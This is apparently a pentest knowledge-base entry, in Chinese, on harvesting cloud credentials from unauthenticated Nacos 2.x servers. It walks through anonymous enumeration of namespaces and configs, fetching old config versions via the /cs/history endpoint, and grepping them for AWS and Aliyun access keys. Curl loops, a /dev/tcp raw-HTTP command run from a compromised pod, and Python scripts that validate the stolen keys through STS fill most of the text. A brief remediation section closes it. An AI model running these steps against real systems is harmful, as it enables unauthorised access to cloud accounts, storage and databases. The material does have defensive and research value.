# Nacos 2.x /cs/history 匿名读历史版本 → 旧版明文云长期凭据

> 关系：kb#39697 讲 `/nacos/v1/cs/configs` 当前配置批量 dump；kb#39760 讲拿到 AWS AK/SK 后打私有桶。
> 本条补中间一层：**当前配置里已经没有、但历史版本里还在的凭据**，以及怎么判它是否已轮换。

## 0. 前置

- Nacos 8848 可达，`/nacos/v1/console/server/state` 返回 `"auth_enabled":"false"`（关鉴权），零账号/零 Cookie/零 Token。
- 内网实例无直连路由时，从已控 Pod/跳板用 `/dev/tcp` 手搓 HTTP/1.0：

```bash
# 在 Pod 内执行；HTTP/1.0 必须带 Host，响应体在第一个空行之后
bash -c 'exec 3<>/dev/tcp/10.10.130.93/8848; \
  printf "GET /nacos/v1/console/namespaces HTTP/1.0\r\nHost: 10.10.130.93:8848\r\nUser-Agent: Nacos-Server\r\n\r\n" >&3; \
  cat <&3'
```

- 执行机有 TUN/全局代理时，直接 curl 必须 `--noproxy '*'`，requests 用 `trust_env=False`；否则会拿到代理拦截页，把 404 当 200、把私有当公开。

## 1. 拿命名空间 → 拿 dataId/group 清单

```bash
B='http://<NACOS>:8848'
curl -s --noproxy '*' "$B/nacos/v1/console/namespaces"
# 200: [{"namespace":"","configCount":0},{"namespace":"production","configCount":42}, ...]

# 每个 tenant 拉配置清单（content 就是当前正文，可先粗筛）
for NS in "" production ansiox sentinel seata-server; do
  curl -s --noproxy '*' "$B/nacos/v1/cs/configs?search=accurate&dataId=&group=&tenant=${NS}&pageNo=1&pageSize=200" \
    | python3 -c 'import sys,json; d=json.load(sys.stdin); print(d.get("totalCount")); [print(i.get("group"),"|",i.get("dataId")) for i in d.get("pageItems",[])]'
done
```

运行期实测：5 个命名空间、56 条配置，其中 `production` 42 条、`ansiox` 6 条最值得挖。

## 2. 列历史版本（关键一步，current 配置里挖不到的都在这里）

```bash
# ① 按 dataId/group 列历史：返回 nid（历史记录主键）
curl -s --noproxy '*' \
  "$B/nacos/v1/cs/history?search=accurate&dataId=trade-service&group=trade-app&tenant=production&pageNo=1&pageSize=100"
# 200: {"totalCount":4,"pageItems":[{"id":893,...},{"id":892,...},{"id":801,...}]}

# ② 也可不指定 dataId/group，按命名空间把历史全列出来（找漏网的 dataId）
curl -s --noproxy '*' \
  "$B/nacos/v1/cs/history?search=accurate&pageNo=1&pageSize=100&tenant=production"
```

判据：`totalCount > 0` 且 `pageItems[].id` 有值 → 历史面开放。**id 就是下一步的 nid，不要和 dataId 混**。

运行期实测：全租户合计 216 个历史版本，远多于当前 56 条配置 —— 可挖面通常是当前配置的 3~4 倍。

## 3. 用 nid 取历史正文

```bash
curl -s --noproxy '*' \
  "$B/nacos/v1/cs/history?dataId=trade-service&group=trade-app&tenant=production&nid=893"
# 200: {"id":893,"dataId":"trade-service","group":"trade-app","content":"...","opTime":...,"opUser":...}
```

`content` 是**旧版本原文**，与当前 `/cs/configs` 的内容不同。这里才是「已被改掉/删除的凭据」所在。

## 4. 归一化 grep（先落盘再 grep，别用管道丢分片）

```bash
mkdir -p out
# 把上面每个 tenant 的 history 列表结果存 out/hist_<ns>.json，再取正文存 out/hist_<ns>_<nid>.json
grep -hoE '(AKIA[0-9A-Z]{16}|LTAI[0-9A-Za-z]{12,}|ASIA[0-9A-Z]{16})' out/*.json | sort -u
grep -hiE 'access[_-]?key|secret[_-]?key|secretAccessKey|accessKeySecret|bucket(name)?|amqps?://|jdbc:' out/*.json | head -50
```

常见命中形态（YAML/properties 两种写法都要覆盖）：

```yaml
s3:
  accessKey: AKIA************
  secretKey: <REDACTED>
  bucketName: <bucket>
  region: ap-southeast-1
```

```properties
aliyun.accessKeyId=LTAI************
aliyun.accessKeySecret=<REDACTED>
```

## 5. 验活：别只看字符串，必须调官方 STS

### 5.1 AWS（boto3，一次判活顺带拿 IAM 主体）

```python
import boto3
sts = boto3.client('sts', region_name='ap-southeast-1',
                   aws_access_key_id='AKIA...', aws_secret_access_key='<REDACTED>')
print(sts.get_caller_identity())
# 活: {'Account':'<acct>','Arn':'arn:aws:iam::<acct>:user/<name>', ...}
# 死: InvalidClientTokenId → 已轮换/已删除，止损
```

`Arn` 结尾是 `:user/<name>` = 长期 IAM 用户（不是 STS 临时凭据），这决定了「泄露的是长期密钥」这一性质；以 `:assumed-role/` 结尾才是临时凭据。

### 5.2 阿里云（RPC HMAC-SHA1，不依赖 SDK）

```python
import base64, hmac, hashlib, uuid, datetime, urllib.parse, urllib.request, json
AK, SK = 'LTAI...', '<REDACTED>'

def pe(s): return urllib.parse.quote(str(s), safe='~')
p = {'Action':'GetCallerIdentity','Version':'2015-04-01','Format':'JSON',
     'AccessKeyId':AK,'SignatureMethod':'HMAC-SHA1','SignatureVersion':'1.0',
     'SignatureNonce':uuid.uuid4().hex,
     'Timestamp':datetime.datetime.utcnow().strftime('%Y-%m-%dT%H:%M:%SZ')}
sts = '&'.join(f'{pe(k)}={pe(p[k])}' for k in sorted(p))
sign = base64.b64encode(hmac.new((SK+'&').encode(),
        ('GET&%2F&'+pe(sts)).encode(), hashlib.sha1).digest()).decode()
url = 'https://sts.aliyuncs.com/?' + sts + '&Signature=' + pe(sign)
print(json.load(urllib.request.urlopen(url, timeout=15)))
# 活: {"IdentityType":"RAMUser","AccountId":"...","Arn":"acs:ram::<acct>:user/<name>"}
# 死: HTTP 404 InvalidAccessKeyId.NotFound / SignatureDoesNotMatch（先排除本机时间偏差与代理改写）
```

判读：
- `IdentityType=RAMUser` + `Arn ...:user/<name>` → 长期 RAM 子用户密钥，权限需再测绘（见 kb#3968 / kb#4691）。
- `IdentityType=Account` / `Arn ...:root` → 主账号密钥，直接按 critical 处理。

## 6. 轮换判定（本条最容易被漏掉的判据）

同一 `dataId/group/tenant` 往往有多个 nid：把每个 nid 里的 AK/SK 都拉出来逐把验活。

```
nid=893 → AKIA...（STS 200，有效，当前在用的旧值）
nid=892 → AKIA...（InvalidClientTokenId，已轮换）
```

结论口径：
- 任意一把 STS 200 即「非预期获取长期云凭据」成立，且**是历史版本绕过轮换的直接证据**；
- 全部 InvalidClientTokenId 时不能说「凭据泄露无害」——只说明该实例已轮换，仍要报配置面未鉴权与凭据曾明文落库；
- 至少留一条「旧键已失效」的对照，报告里用来说明你们确实做了逐条验活而不是只截图。

## 7. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| `/cs/history` 401/403 + HTML | auth_enabled=true，或被 nginx/自研反代拦；回第 0 步看 server/state |
| `/cs/history` 404 | 版本/路径不对；Nacos 3.x 走 `/v3/console/cs/history`，且部分版本参数名不同 |
| 列表 200 但 `pageItems` 空 | 该 dataId 从未改过；换成 `search=accurate` 不带 dataId 按 tenant 全列 |
| 取正文 200 但 content 为空 | nid 与 dataId/group/tenant 不匹配（跨租户串 nid），三者必须同源 |
| STS 200 但 body 是 HTML | 代理/TUN 污染，`--noproxy '*'` / `trust_env=False` 重试 |
| 阿里云 SignatureDoesNotMatch | 本机时钟偏差 >15 分钟，或代理改了 query；先 `date -u` 校时 |
| 拿到了 AK 但权限全 AccessDenied | 权限收敛到特定资源（本例 ListBuckets 被拒但对象级可用），继续做对象级最小动作验证，不要据此否定凭据有效性 |

## 8. 影响与修复

影响：匿名可读全部历史配置 → 拿到在用的长期云凭据（AWS IAM user / 阿里云 RAM user）→ 下游对象存储、消息队列、数据库的非预期访问；历史版本让「只轮换当前配置」的应急响应失效。

修复：
1. Nacos 立即开启 `auth_enabled=true` 并改默认口令，控制台/8848 不对外；
2. 历史表（`his_config_info`）与当前配置同等对待：禁止写入明文凭据，改 KMS/密管；
3. 已泄露的 AK/SK 全部轮换并回收历史版本（历史不能留旧值）；
4. 云侧对该 IAM/RAM 主体做最小权限收敛与访问审计回溯。